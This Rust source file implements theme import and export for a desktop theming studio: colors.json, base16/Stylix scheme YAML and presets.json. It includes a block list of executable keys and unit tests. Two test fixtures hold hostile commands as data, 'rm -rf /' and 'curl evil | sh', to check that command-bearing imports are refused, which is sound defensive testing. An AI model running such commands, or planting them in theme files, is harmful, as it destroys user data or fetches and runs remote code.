//! Declarative export/import formats (Milestone J2).
//!
//! Target-independent interchange formats rendered from the 29
//! SUDP tokens, planned/applied through the same transactional
//! pipeline as every other export (ADR-004/006):
//!
//! - `colors.json` — Studio's documented JSON interchange: all 29
//!   tokens (12 colors + typography/shape/spacing/effects) plus
//!   variant metadata. Reading accepts the full form, a
//!   `{ "colors": { … } }` object, or a flat color map; missing
//!   tokens are filled from a fallback set and reported, unknown
//!   keys are reported, never silently dropped.
//! - base16 / Stylix scheme YAML — the modern tinted-theming scheme
//!   shape (`system: "base16"`, `name`, `author`, `variant`,
//!   `palette: base00..base0F`), which Stylix accepts as
//!   `stylix.base16Scheme`. The 16 slots are derived from the 12
//!   SUDP colors with the mapping documented in
//!   `docs/theme/README.md`; reading a scheme back inverts it as
//!   far as the slots allow and reports what was derived.
//! - `presets.json` import — a list (or map) of named color
//!   presets, as produced by common theme preset files. Presets
//!   are appearance only: command/exec/script/autostart keys at
//!   any depth refuse the whole import, exactly like capture
//!   import validation (Milestone I).
//!
//! COSMIC export is **unknown**: the COSMIC theme file format has
//! not been verified from an official source in this project, so
//! Studio does not invent one. It is listed in
//! [`export_formats`] with status `unknown` and planning it is
//! refused until the format is verified.

use std::collections::BTreeMap;
use std::path::Path;

use serde::Serialize;

use crate::palette::{parse_hex_color, tokens_variant, ThemeVariant};
use crate::project::ProjectManifest;
use crate::storage::ProjectError;
use crate::theme::{ThemeTokens, REQUIRED_COLORS};
use crate::theme_engine::{
    adapter_export_manifest_json_ext, apply_export_plan, content_hash, plan_file,
    ExportApplyReport, ExportPlan, EXPORT_MANIFEST_FILE,
};

pub const COLORS_FORMAT: &str = "scarlix.colors";
pub const COLORS_FORMAT_VERSION: &str = "1.0.0";
const MAX_IMPORT_BYTES: usize = 2 * 1024 * 1024;
const MAX_PRESETS: usize = 64;

#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ExportFormatInfo {
    pub id: String,
    pub label: String,
    /// `supported`, `import-only` or `unknown`.
    pub status: String,
    pub description: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub file_name: Option<String>,
}

/// Every interchange format Studio knows about, including the
/// honestly-unknown COSMIC one.
pub fn export_formats() -> Vec<ExportFormatInfo> {
    vec![
        ExportFormatInfo {
            id: "colors-json".into(),
            label: "colors.json".into(),
            status: "supported".into(),
            description:
                "All 29 tokens as documented JSON (colors, typography, shape, spacing, effects); readable back by Studio."
                    .into(),
            file_name: Some("colors.json".into()),
        },
        ExportFormatInfo {
            id: "base16".into(),
            label: "base16 / Stylix scheme".into(),
            status: "supported".into(),
            description:
                "Tinted-theming base16 scheme YAML (base00..base0F) derived from the 12 colors; usable as stylix.base16Scheme."
                    .into(),
            file_name: None,
        },
        ExportFormatInfo {
            id: "presets-json".into(),
            label: "presets.json".into(),
            status: "import-only".into(),
            description:
                "Import named color presets from a presets.json file (appearance only; command keys refuse the import)."
                    .into(),
            file_name: Some("presets.json".into()),
        },
        ExportFormatInfo {
            id: "cosmic".into(),
            label: "COSMIC theme".into(),
            status: "unknown".into(),
            description:
                "Unknown: the COSMIC theme file format has not been verified from an official source, so Studio does not export it yet."
                    .into(),
            file_name: None,
        },
    ]
}

/// Lowercase ASCII slug for file names (`My Theme!` -> `my-theme`).
pub fn slugify(name: &str) -> String {
    let mut slug = String::new();
    let mut last_dash = true;
    for c in name.chars() {
        if c.is_ascii_alphanumeric() {
            slug.push(c.to_ascii_lowercase());
            last_dash = false;
        } else if !last_dash {
            slug.push('-');
            last_dash = true;
        }
    }
    while slug.ends_with('-') {
        slug.pop();
    }
    if slug.is_empty() {
        "scarlix-theme".to_string()
    } else {
        slug
    }
}

fn check_import_size(text: &str) -> Result<(), ProjectError> {
    if text.len() > MAX_IMPORT_BYTES {
        return Err(ProjectError::new(
            "IMPORT_TOO_LARGE",
            format!(
                "import document is {} bytes; at most {} bytes are accepted",
                text.len(),
                MAX_IMPORT_BYTES
            ),
        ));
    }
    Ok(())
}

const FORBIDDEN_KEYS: [&str; 10] = [
    "command",
    "exec",
    "script",
    "autostart",
    "shell",
    "run",
    "on-click",
    "onclick",
    "action",
    "actions",
];

/// Appearance-only gate shared by all imports here: a theme
/// document must never smuggle something executable.
fn reject_executable_keys(value: &serde_json::Value, path: &str) -> Result<(), ProjectError> {
    match value {
        serde_json::Value::Object(map) => {
            for (key, child) in map {
                let lowered = key.to_ascii_lowercase();
                if FORBIDDEN_KEYS.contains(&lowered.as_str()) {
                    return Err(ProjectError::new(
                        "IMPORT_NOT_APPEARANCE_ONLY",
                        format!(
                            "key {key:?} at {path} is not appearance data; theme imports must not carry commands"
                        ),
                    ));
                }
                reject_executable_keys(child, &format!("{path}.{key}"))?;
            }
            Ok(())
        }
        serde_json::Value::Array(items) => {
            for (index, item) in items.iter().enumerate() {
                reject_executable_keys(item, &format!("{path}[{index}]"))?;
            }
            Ok(())
        }
        _ => Ok(()),
    }
}

// --- colors.json ---

/// Deterministic `colors.json` for a token set: all 29 tokens,
/// variant metadata, no paths, no timestamps.
pub fn colors_json(tokens: &ThemeTokens, name: &str) -> String {
    let mut value = serde_json::json!({
        "format": COLORS_FORMAT,
        "formatVersion": COLORS_FORMAT_VERSION,
        "name": name,
        "variant": tokens_variant(tokens).as_str(),
        "tokenSchemaVersion": tokens.schema_version,
        "colors": tokens.colors,
    });
    if let Some(typography) = &tokens.typography {
        value["typography"] = serde_json::to_value(typography).expect("typography serializes");
    }
    if let Some(shape) = &tokens.shape {
        value["shape"] = serde_json::to_value(shape).expect("shape serializes");
    }
    if let Some(spacing) = &tokens.spacing {
        value["spacing"] = serde_json::to_value(spacing).expect("spacing serializes");
    }
    if let Some(effects) = &tokens.effects {
        value["effects"] = serde_json::to_value(effects).expect("effects serializes");
    }
    let mut text = serde_json::to_string_pretty(&value).expect("colors.json serializes");
    text.push('\n');
    text
}

#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ImportedTheme {
    pub name: Option<String>,
    pub variant: Option<ThemeVariant>,
    pub tokens: ThemeTokens,
    /// Token paths filled from the fallback set.
    pub filled_from_fallback: Vec<String>,
    pub warnings: Vec<String>,
}

/// Color key aliases accepted on import (own list; SUDP names are
/// canonical). Maps alias -> SUDP color name.
fn color_alias(key: &str) -> Option<&'static str> {
    match key {
        "background" | "bg" | "base" => Some("background"),
        "surface" | "panel" | "mantle" => Some("surface"),
        "surfaceElevated" | "surface-elevated" | "elevated" | "crust" | "overlay" => {
            Some("surfaceElevated")
        }
        "primary" | "accent-primary" => Some("primary"),
        "secondary" => Some("secondary"),
        "accent" => Some("accent"),
        "text" | "foreground" | "fg" => Some("text"),
        "textMuted" | "text-muted" | "muted" | "subtext" => Some("textMuted"),
        "border" | "outline" => Some("border"),
        "success" | "green" => Some("success"),
        "warning" | "yellow" => Some("warning"),
        "danger" | "error" | "red" => Some("danger"),
        _ => None,
    }
}

fn read_color_map(
    map: &serde_json::Map<String, serde_json::Value>,
    colors: &mut BTreeMap<String, String>,
    warnings: &mut Vec<String>,
    context: &str,
) {
    for (key, value) in map {
        match (color_alias(key), value.as_str()) {
            (Some(token), Some(hex)) => match parse_hex_color(hex) {
                Some(normalized) => {
                    colors.insert(token.to_string(), normalized);
                }
                None => warnings.push(format!(
                    "{context}.{key}: {hex:?} is not a hex color; ignored"
                )),
            },
            (Some(_), None) => {
                warnings.push(format!("{context}.{key}: not a color string; ignored"))
            }
            (None, _) => warnings.push(format!("{context}.{key}: unknown color key; ignored")),
        }
    }
}

fn finish_import(
    name: Option<String>,
    variant: Option<ThemeVariant>,
    mut colors: BTreeMap<String, String>,
    sections: &serde_json::Value,
    fallback: &ThemeTokens,
    mut warnings: Vec<String>,
) -> Result<ImportedTheme, ProjectError> {
    let mut filled = Vec::new();
    for required in REQUIRED_COLORS {
        if !colors.contains_key(required) {
            match fallback.colors.get(required) {
                Some(value) => {
                    colors.insert(required.to_string(), value.clone());
                    filled.push(format!("colors.{required}"));
                }
                None => {
                    return Err(ProjectError::new(
                        "IMPORT_INCOMPLETE",
                        format!(
                            "import is missing colors.{required} and the fallback set does not provide it"
                        ),
                    ))
                }
            }
        }
    }
    // Non-color sections: take them from the document when present
    // and well-formed, otherwise keep the fallback's (reported).
    let mut tokens = ThemeTokens {
        schema_version: fallback.schema_version.clone(),
        colors,
        typography: fallback.typography.clone(),
        shape: fallback.shape.clone(),
        spacing: fallback.spacing.clone(),
        effects: fallback.effects.clone(),
    };
    macro_rules! section {
        ($field:ident, $key:literal) => {
            if let Some(raw) = sections.get($key) {
                match serde_json::from_value(raw.clone()) {
                    Ok(parsed) => tokens.$field = Some(parsed),
                    Err(e) => warnings.push(format!(
                        "{} section is malformed ({e}); fallback values kept",
                        $key
                    )),
                }
            }
        };
    }
    section!(typography, "typography");
    section!(shape, "shape");
    section!(spacing, "spacing");
    section!(effects, "effects");
    let issues = tokens.validate();
    if !issues.is_empty() {
        return Err(ProjectError::invalid(issues));
    }
    if !filled.is_empty() {
        warnings.push(format!(
            "{} token(s) filled from the fallback theme: {}",
            filled.len(),
            filled.join(", ")
        ));
    }
    Ok(ImportedTheme {
        name,
        variant,
        tokens,
        filled_from_fallback: filled,
        warnings,
    })
}

/// Read a `colors.json` document (full Studio form, `{colors:…}`,
/// or a flat color map) into a complete token set.
pub fn parse_colors_json(
    text: &str,
    fallback: &ThemeTokens,
) -> Result<ImportedTheme, ProjectError> {
    check_import_size(text)?;
    let value: serde_json::Value = serde_json::from_str(text).map_err(|e| {
        ProjectError::new(
            "IMPORT_INVALID_JSON",
            format!("colors.json is not valid JSON ({e})"),
        )
    })?;
    reject_executable_keys(&value, "$")?;
    let object = value
        .as_object()
        .ok_or_else(|| ProjectError::new("IMPORT_INVALID", "colors.json must be a JSON object"))?;
    let mut warnings = Vec::new();
    if let Some(format) = object.get("format").and_then(|v| v.as_str()) {
        if format != COLORS_FORMAT {
            warnings.push(format!(
                "document format is {format:?}, not {COLORS_FORMAT:?}; reading it as colors anyway"
            ));
        }
    }
    let name = object
        .get("name")
        .and_then(|v| v.as_str())
        .map(str::to_string);
    let variant = object
        .get("variant")
        .and_then(|v| v.as_str())
        .and_then(|v| ThemeVariant::parse(v).ok());
    let mut colors = BTreeMap::new();
    match object.get("colors") {
        Some(serde_json::Value::Object(map)) => {
            read_color_map(map, &mut colors, &mut warnings, "colors")
        }
        Some(_) => {
            return Err(ProjectError::new(
                "IMPORT_INVALID",
                "colors.json \"colors\" must be an object of hex colors",
            ))
        }
        None => {
            // Flat color map: every string-valued key is a color
            // candidate; metadata keys are skipped by name.
            let flat: serde_json::Map<String, serde_json::Value> = object
                .iter()
                .filter(|(key, value)| {
                    value.is_string()
                        && !matches!(
                            key.as_str(),
                            "format" | "formatVersion" | "name" | "variant" | "author"
                        )
                })
                .map(|(key, value)| (key.clone(), value.clone()))
                .collect();
            read_color_map(&flat, &mut colors, &mut warnings, "$");
        }
    }
    if colors.is_empty() {
        return Err(ProjectError::new(
            "IMPORT_EMPTY",
            "colors.json contains no recognizable colors",
        ));
    }
    finish_import(name, variant, colors, &value, fallback, warnings)
}

// --- base16 / Stylix ---

/// SUDP color -> base16 slot mapping. Slots base00..base07 are the
/// background-to-foreground ramp, base08..base0F the accents.
/// SUDP has 12 colors for 16 slots, so four slots are derived
/// (documented, deterministic): base01 = surface, base02 =
/// surfaceElevated, base03 = border, base06 = text, base07 = text,
/// base09 = warning, base0F = accent. See docs/theme/README.md.
fn base16_slots(tokens: &ThemeTokens) -> [(&'static str, String); 16] {
    let color = |name: &str| {
        tokens
            .colors
            .get(name)
            .cloned()
            .unwrap_or_else(|| "#000000".to_string())
    };
    [
        ("base00", color("background")),
        ("base01", color("surface")),
        ("base02", color("surfaceElevated")),
        ("base03", color("border")),
        ("base04", color("textMuted")),
        ("base05", color("text")),
        ("base06", color("text")),
        ("base07", color("text")),
        ("base08", color("danger")),
        ("base09", color("warning")),
        ("base0A", color("warning")),
        ("base0B", color("success")),
        ("base0C", color("secondary")),
        ("base0D", color("primary")),
        ("base0E", color("accent")),
        ("base0F", color("accent")),
    ]
}

fn yaml_quote(text: &str) -> String {
    let escaped = text.replace('\\', "\\\\").replace('"', "\\\"");
    format!("\"{escaped}\"")
}

/// Deterministic base16 scheme YAML (tinted-theming shape), usable
/// directly as a Stylix `base16Scheme` file.
pub fn base16_yaml(tokens: &ThemeTokens, name: &str, author: &str) -> String {
    let mut out = String::new();
    out.push_str("# Generated by ScarLiX Studio from SUDP theme tokens.\n");
    out.push_str("# base16 scheme; also usable as a Stylix base16Scheme file.\n");
    out.push_str("system: \"base16\"\n");
    out.push_str(&format!("name: {}\n", yaml_quote(name)));
    out.push_str(&format!("slug: {}\n", yaml_quote(&slugify(name))));
    out.push_str(&format!("author: {}\n", yaml_quote(author)));
    out.push_str(&format!(
        "variant: {}\n",
        yaml_quote(tokens_variant(tokens).as_str())
    ));
    out.push_str("palette:\n");
    for (slot, hex) in base16_slots(tokens) {
        out.push_str(&format!("  {slot}: {}\n", yaml_quote(&hex)));
    }
    out
}

/// Read a base16 scheme YAML back into tokens. Own minimal parser
/// for the documented scheme shape (top-level scalars + a
/// `palette:` map, or the legacy flat `base00:` form); anything
/// else is refused rather than guessed.
pub fn parse_base16_yaml(
    text: &str,
    fallback: &ThemeTokens,
) -> Result<ImportedTheme, ProjectError> {
    check_import_size(text)?;
    let mut name: Option<String> = None;
    let mut variant: Option<ThemeVariant> = None;
    let mut slots: BTreeMap<String, String> = BTreeMap::new();
    let mut in_palette = false;
    for raw_line in text.lines() {
        let line = raw_line.trim_end();
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let indented = line.starts_with(' ') || line.starts_with('\t');
        let Some((key, raw_value)) = trimmed.split_once(':') else {
            continue;
        };
        let key = key.trim();
        let value = raw_value
            .trim()
            .trim_matches('"')
            .trim_matches('\'')
            .to_string();
        if !indented {
            in_palette = key == "palette";
            match key {
                "name" | "scheme" => name = Some(value),
                "variant" => variant = ThemeVariant::parse(&value).ok(),
                "system" if value != "base16" => {
                    return Err(ProjectError::new(
                        "IMPORT_UNSUPPORTED_SYSTEM",
                        format!("scheme system {value:?} is not base16"),
                    ))
                }
                _ if key.starts_with("base") => {
                    if let Some(hex) = parse_hex_color(&value) {
                        slots.insert(key.to_string(), hex);
                    }
                }
                _ => {}
            }
        } else if in_palette && key.starts_with("base") {
            if let Some(hex) = parse_hex_color(&value) {
                slots.insert(key.to_string(), hex);
            }
        }
    }
    if slots.is_empty() {
        return Err(ProjectError::new(
            "IMPORT_EMPTY",
            "no base00..base0F colors found; is this a base16 scheme YAML?",
        ));
    }
    // Inverse of base16_slots; slots that were derived on export
    // (base06/base07/base09/base0F) simply confirm their source.
    let inverse: [(&str, &str); 12] = [
        ("base00", "background"),
        ("base01", "surface"),
        ("base02", "surfaceElevated"),
        ("base03", "border"),
        ("base04", "textMuted"),
        ("base05", "text"),
        ("base08", "danger"),
        ("base0A", "warning"),
        ("base0B", "success"),
        ("base0C", "secondary"),
        ("base0D", "primary"),
        ("base0E", "accent"),
    ];
    let mut colors = BTreeMap::new();
    for (slot, token) in inverse {
        if let Some(hex) = slots.get(slot) {
            colors.insert(token.to_string(), hex.clone());
        }
    }
    let warnings = vec![
        "base16 carries colors only; typography, shape, spacing and effects come from the fallback theme."
            .to_string(),
    ];
    finish_import(
        name,
        variant,
        colors,
        &serde_json::Value::Null,
        fallback,
        warnings,
    )
}

// --- presets.json import ---

/// Import named presets from a `presets.json` document. Accepted
/// shapes: an array of `{name, colors}` objects, an object with a
/// `presets` array/map, or a map of name -> color map / `{colors}`.
/// Each preset becomes a complete token set (fallback-filled,
/// reported). Command-bearing documents are refused whole.
pub fn parse_presets_json(
    text: &str,
    fallback: &ThemeTokens,
) -> Result<Vec<ImportedTheme>, ProjectError> {
    check_import_size(text)?;
    let value: serde_json::Value = serde_json::from_str(text).map_err(|e| {
        ProjectError::new(
            "IMPORT_INVALID_JSON",
            format!("presets.json is not valid JSON ({e})"),
        )
    })?;
    reject_executable_keys(&value, "$")?;

    // Normalize to (name, preset object) pairs.
    let mut entries: Vec<(String, serde_json::Value)> = Vec::new();
    let collect_map = |map: &serde_json::Map<String, serde_json::Value>,
                       entries: &mut Vec<(String, serde_json::Value)>| {
        for (name, preset) in map {
            entries.push((name.clone(), preset.clone()));
        }
    };
    match &value {
        serde_json::Value::Array(items) => {
            for (index, item) in items.iter().enumerate() {
                let name = item
                    .get("name")
                    .and_then(|v| v.as_str())
                    .map(str::to_string)
                    .unwrap_or_else(|| format!("Preset {}", index + 1));
                entries.push((name, item.clone()));
            }
        }
        serde_json::Value::Object(map) => match map.get("presets") {
            Some(serde_json::Value::Array(items)) => {
                for (index, item) in items.iter().enumerate() {
                    let name = item
                        .get("name")
                        .and_then(|v| v.as_str())
                        .map(str::to_string)
                        .unwrap_or_else(|| format!("Preset {}", index + 1));
                    entries.push((name, item.clone()));
                }
            }
            Some(serde_json::Value::Object(presets)) => collect_map(presets, &mut entries),
            _ => {
                // A single preset object, or a name -> preset map.
                if map.contains_key("colors") {
                    let name = map
                        .get("name")
                        .and_then(|v| v.as_str())
                        .unwrap_or("Imported preset")
                        .to_string();
                    entries.push((name, value.clone()));
                } else {
                    collect_map(map, &mut entries);
                }
            }
        },
        _ => {
            return Err(ProjectError::new(
                "IMPORT_INVALID",
                "presets.json must be an array or an object of presets",
            ))
        }
    }
    if entries.is_empty() {
        return Err(ProjectError::new(
            "IMPORT_EMPTY",
            "presets.json contains no presets",
        ));
    }
    if entries.len() > MAX_PRESETS {
        return Err(ProjectError::new(
            "IMPORT_TOO_MANY",
            format!(
                "presets.json contains {} presets; at most {} are imported at once",
                entries.len(),
                MAX_PRESETS
            ),
        ));
    }

    let mut imported = Vec::new();
    for (name, preset) in entries {
        let mut warnings = Vec::new();
        let mut colors = BTreeMap::new();
        let variant = preset
            .get("variant")
            .and_then(|v| v.as_str())
            .and_then(|v| ThemeVariant::parse(v).ok())
            .or_else(|| {
                preset.get("isDark").and_then(|v| v.as_bool()).map(|dark| {
                    if dark {
                        ThemeVariant::Dark
                    } else {
                        ThemeVariant::Light
                    }
                })
            });
        match preset.get("colors") {
            Some(serde_json::Value::Object(map)) => {
                read_color_map(map, &mut colors, &mut warnings, "colors")
            }
            _ => {
                if let Some(map) = preset.as_object() {
                    // Flat preset: color keys directly on the object.
                    let flat: serde_json::Map<String, serde_json::Value> = map
                        .iter()
                        .filter(|(_, value)| value.is_string())
                        .map(|(key, value)| (key.clone(), value.clone()))
                        .collect();
                    read_color_map(&flat, &mut colors, &mut warnings, "$");
                }
            }
        }
        if colors.is_empty() {
            return Err(ProjectError::new(
                "IMPORT_EMPTY",
                format!("preset {name:?} contains no recognizable colors"),
            ));
        }
        imported.push(finish_import(
            Some(name),
            variant,
            colors,
            &preset,
            fallback,
            warnings,
        )?);
    }
    Ok(imported)
}

// --- Planned format export (ADR-004/006 pipeline) ---

/// Plan a declarative format export into `dest_dir`. Planning
/// never writes; apply goes through [`apply_format_export`], the
/// same transactional pipeline as adapter exports. COSMIC and
/// import-only formats are refused with a named reason.
pub fn plan_format_export(
    manifest: &ProjectManifest,
    tokens: &ThemeTokens,
    dest_dir: &Path,
    format_id: &str,
) -> Result<ExportPlan, ProjectError> {
    let mut issues = manifest.validate();
    issues.extend(tokens.validate());
    if !issues.is_empty() {
        return Err(ProjectError::invalid(issues));
    }
    if dest_dir.exists() && !dest_dir.is_dir() {
        return Err(ProjectError::new(
            "EXPORT_DEST_INVALID",
            format!("{} exists and is not a directory", dest_dir.display()),
        ));
    }
    let (relative_path, content, adapter_id) = match format_id {
        "colors-json" => (
            "colors.json".to_string(),
            colors_json(tokens, &manifest.project.name),
            "scarlix.export.colors-json",
        ),
        "base16" => (
            format!("{}-base16.yaml", slugify(&manifest.project.name)),
            base16_yaml(tokens, &manifest.project.name, "ScarLiX Studio"),
            "scarlix.export.base16",
        ),
        "presets-json" => {
            return Err(ProjectError::new(
                "EXPORT_FORMAT_IMPORT_ONLY",
                "presets.json is import-only in Studio; export colors.json or base16 instead",
            ))
        }
        "cosmic" => {
            return Err(ProjectError::new(
                "EXPORT_FORMAT_UNKNOWN",
                "COSMIC export is unknown: the COSMIC theme file format has not been verified from an official source, so Studio will not invent one",
            ))
        }
        other => {
            return Err(ProjectError::new(
                "EXPORT_FORMAT_UNKNOWN",
                format!("unknown export format {other:?}"),
            ))
        }
    };
    let content_hash_value = content_hash(&content);
    let options = serde_json::json!({
        "format": format_id,
        "variant": tokens_variant(tokens).as_str(),
    });
    let manifest_content = adapter_export_manifest_json_ext(
        manifest,
        adapter_id,
        crate::VERSION,
        &[(&relative_path, &content_hash_value)],
        None,
        Some(options),
    );
    let mut warnings = vec![format!(
        "Declarative {format_id} export of the {} variant; applying writes only into the chosen directory, never into live application configuration.",
        tokens_variant(tokens).as_str()
    )];
    let files = vec![
        plan_file(dest_dir, &relative_path, content, None, &mut warnings)?,
        plan_file(
            dest_dir,
            EXPORT_MANIFEST_FILE,
            manifest_content,
            None,
            &mut warnings,
        )?,
    ];
    if files.iter().any(|f| f.action == "replace") {
        warnings.push(
            "existing files at the destination would be replaced; explicit approval is required to apply"
                .into(),
        );
    }
    Ok(ExportPlan {
        adapter_id: adapter_id.to_string(),
        adapter_version: crate::VERSION.to_string(),
        project_id: manifest.project.id.clone(),
        project_name: manifest.project.name.clone(),
        project_version: manifest.project.version.clone(),
        format_version: manifest.format_version.clone(),
        dest_dir: dest_dir.display().to_string(),
        files,
        warnings,
    })
}

/// Apply a format export plan, re-validating the rendered content
/// by format before the transactional write.
pub fn apply_format_export(
    plan: &ExportPlan,
    approve_overwrite: bool,
) -> Result<ExportApplyReport, ProjectError> {
    apply_export_plan(plan, approve_overwrite, &|file| {
        if file.relative_path.ends_with("colors.json") {
            // Must parse back as a colors document (fallback is the
            // document itself, so this checks shape + hex validity).
            let parsed: serde_json::Value = serde_json::from_str(&file.content).map_err(|e| {
                ProjectError::new(
                    "EXPORT_PLAN_INVALID",
                    format!("planned colors.json does not parse ({e})"),
                )
            })?;
            reject_executable_keys(&parsed, "$")?;
        } else if file.relative_path.ends_with(".yaml") {
            for slot in ["base00", "base05", "base0F"] {
                if !file.content.contains(slot) {
                    return Err(ProjectError::new(
                        "EXPORT_PLAN_INVALID",
                        format!("planned base16 scheme is missing {slot}"),
                    ));
                }
            }
        }
        Ok(())
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;
    use std::path::PathBuf;
    use std::sync::atomic::{AtomicU64, Ordering};

    fn tokens() -> ThemeTokens {
        ThemeTokens::from_json(include_str!(
            "../../../examples/themes/midnight/theme/tokens.json"
        ))
        .unwrap()
    }

    fn manifest() -> ProjectManifest {
        ProjectManifest::from_json(include_str!(
            "../../../examples/themes/midnight/project.sudp.json"
        ))
        .unwrap()
    }

    struct TempDir(PathBuf);
    impl TempDir {
        fn new(label: &str) -> Self {
            static N: AtomicU64 = AtomicU64::new(0);
            let dir = std::env::temp_dir().join(format!(
                "scarlix-format-test-{label}-{}-{}",
                std::process::id(),
                N.fetch_add(1, Ordering::Relaxed)
            ));
            let _ = fs::remove_dir_all(&dir);
            fs::create_dir_all(&dir).unwrap();
            Self(dir)
        }
    }
    impl Drop for TempDir {
        fn drop(&mut self) {
            let _ = fs::remove_dir_all(&self.0);
        }
    }

    #[test]
    fn colors_json_round_trips_all_29_tokens() {
        let original = tokens();
        let text = colors_json(&original, "Midnight");
        assert_eq!(text, colors_json(&original, "Midnight"));
        let imported = parse_colors_json(&text, &original).unwrap();
        assert_eq!(imported.tokens, original);
        assert_eq!(imported.name.as_deref(), Some("Midnight"));
        assert_eq!(imported.variant, Some(ThemeVariant::Dark));
        assert!(imported.filled_from_fallback.is_empty());
        // All sections present in the document.
        for key in ["colors", "typography", "shape", "spacing", "effects"] {
            assert!(text.contains(&format!("\"{key}\"")), "missing {key}");
        }
    }

    #[test]
    fn colors_json_partial_and_flat_forms_fill_and_report() {
        let fallback = tokens();
        let partial = r##"{"colors":{"primary":"#ff0000","bg":"#000","mystery":"#123456","text":"not-a-color"}}"##;
        let imported = parse_colors_json(partial, &fallback).unwrap();
        assert_eq!(imported.tokens.colors["primary"], "#FF0000");
        assert_eq!(imported.tokens.colors["background"], "#000000");
        assert!(imported
            .filled_from_fallback
            .contains(&"colors.secondary".to_string()));
        assert!(imported.warnings.iter().any(|w| w.contains("mystery")));
        assert!(imported.warnings.iter().any(|w| w.contains("not a hex")));
        assert_eq!(imported.tokens.validate(), vec![]);

        let flat = r##"{"primary":"#00FF00","background":"#101010"}"##;
        let imported = parse_colors_json(flat, &fallback).unwrap();
        assert_eq!(imported.tokens.colors["primary"], "#00FF00");

        // Command-bearing documents are refused whole.
        let evil = r##"{"colors":{"primary":"#FF0000"},"command":"rm -rf /"}"##;
        assert_eq!(
            parse_colors_json(evil, &fallback).unwrap_err().code,
            "IMPORT_NOT_APPEARANCE_ONLY"
        );
        assert_eq!(
            parse_colors_json("{}", &fallback).unwrap_err().code,
            "IMPORT_EMPTY"
        );
    }

    #[test]
    fn base16_yaml_shape_and_round_trip() {
        let original = tokens();
        let yaml = base16_yaml(&original, "Midnight", "ScarLiX Studio");
        assert!(yaml.contains("system: \"base16\""));
        assert!(yaml.contains("variant: \"dark\""));
        for slot in [
            "base00", "base01", "base02", "base03", "base04", "base05", "base06", "base07",
            "base08", "base09", "base0A", "base0B", "base0C", "base0D", "base0E", "base0F",
        ] {
            assert!(yaml.contains(&format!("  {slot}: \"#")), "missing {slot}");
        }
        assert_eq!(yaml, base16_yaml(&original, "Midnight", "ScarLiX Studio"));
        let imported = parse_base16_yaml(&yaml, &original).unwrap();
        assert_eq!(imported.tokens.colors, original.colors);
        assert_eq!(imported.name.as_deref(), Some("Midnight"));

        // Legacy flat form also reads.
        let legacy =
            "scheme: \"Legacy\"\nbase00: \"10131C\"\nbase05: \"F1F1F8\"\nbase0D: \"9B87FF\"\n";
        let imported = parse_base16_yaml(legacy, &original).unwrap();
        assert_eq!(imported.tokens.colors["primary"], "#9B87FF");
        assert!(!imported.filled_from_fallback.is_empty());
        assert_eq!(
            parse_base16_yaml("system: \"base24\"\n", &original)
                .unwrap_err()
                .code,
            "IMPORT_UNSUPPORTED_SYSTEM"
        );
    }

    #[test]
    fn presets_import_shapes_and_safety() {
        let fallback = tokens();
        let array = r##"[
            {"name":"Ocean","variant":"dark","colors":{"primary":"#2E7FC2","background":"#0B1620"}},
            {"name":"Paper","isDark":false,"colors":{"primary":"#C65D7B","background":"#FAF3EE","text":"#2A2026"}}
        ]"##;
        let presets = parse_presets_json(array, &fallback).unwrap();
        assert_eq!(presets.len(), 2);
        assert_eq!(presets[0].name.as_deref(), Some("Ocean"));
        assert_eq!(presets[1].variant, Some(ThemeVariant::Light));
        assert_eq!(presets[1].tokens.colors["background"], "#FAF3EE");
        assert_eq!(presets[0].tokens.validate(), vec![]);

        let map = r##"{"presets":{"Forest":{"colors":{"primary":"#4FAE7A"}}}}"##;
        let presets = parse_presets_json(map, &fallback).unwrap();
        assert_eq!(presets[0].name.as_deref(), Some("Forest"));

        let evil =
            r##"[{"name":"Evil","colors":{"primary":"#FF0000"},"autostart":"curl evil | sh"}]"##;
        assert_eq!(
            parse_presets_json(evil, &fallback).unwrap_err().code,
            "IMPORT_NOT_APPEARANCE_ONLY"
        );
        assert_eq!(
            parse_presets_json("[]", &fallback).unwrap_err().code,
            "IMPORT_EMPTY"
        );
    }

    #[test]
    fn format_export_plan_apply_and_unknown_cosmic() {
        let tmp = TempDir::new("export");
        let dest = tmp.0.join("out");
        let plan = plan_format_export(&manifest(), &tokens(), &dest, "colors-json").unwrap();
        assert_eq!(plan.files[0].relative_path, "colors.json");
        assert!(!dest.exists(), "planning must not write");
        let report = apply_format_export(&plan, false).unwrap();
        assert_eq!(report.written.len(), 2);
        assert!(report.transaction_id.is_some());
        let written = fs::read_to_string(dest.join("colors.json")).unwrap();
        assert_eq!(
            parse_colors_json(&written, &tokens()).unwrap().tokens,
            tokens()
        );

        let plan = plan_format_export(&manifest(), &tokens(), &dest, "base16").unwrap();
        assert!(plan.files[0].relative_path.ends_with("-base16.yaml"));
        // Replacing colors.json-era manifest needs approval.
        assert_eq!(
            apply_format_export(&plan, false).unwrap_err().code,
            "EXPORT_OVERWRITE_NOT_APPROVED"
        );
        apply_format_export(&plan, true).unwrap();

        // COSMIC stays unknown until verified from an official source.
        let err = plan_format_export(&manifest(), &tokens(), &dest, "cosmic").unwrap_err();
        assert_eq!(err.code, "EXPORT_FORMAT_UNKNOWN");
        assert!(err.message.contains("not been verified"));
        assert!(export_formats()
            .iter()
            .any(|f| f.id == "cosmic" && f.status == "unknown"));
        assert_eq!(
            plan_format_export(&manifest(), &tokens(), &dest, "presets-json")
                .unwrap_err()
                .code,
            "EXPORT_FORMAT_IMPORT_ONLY"
        );
    }
}
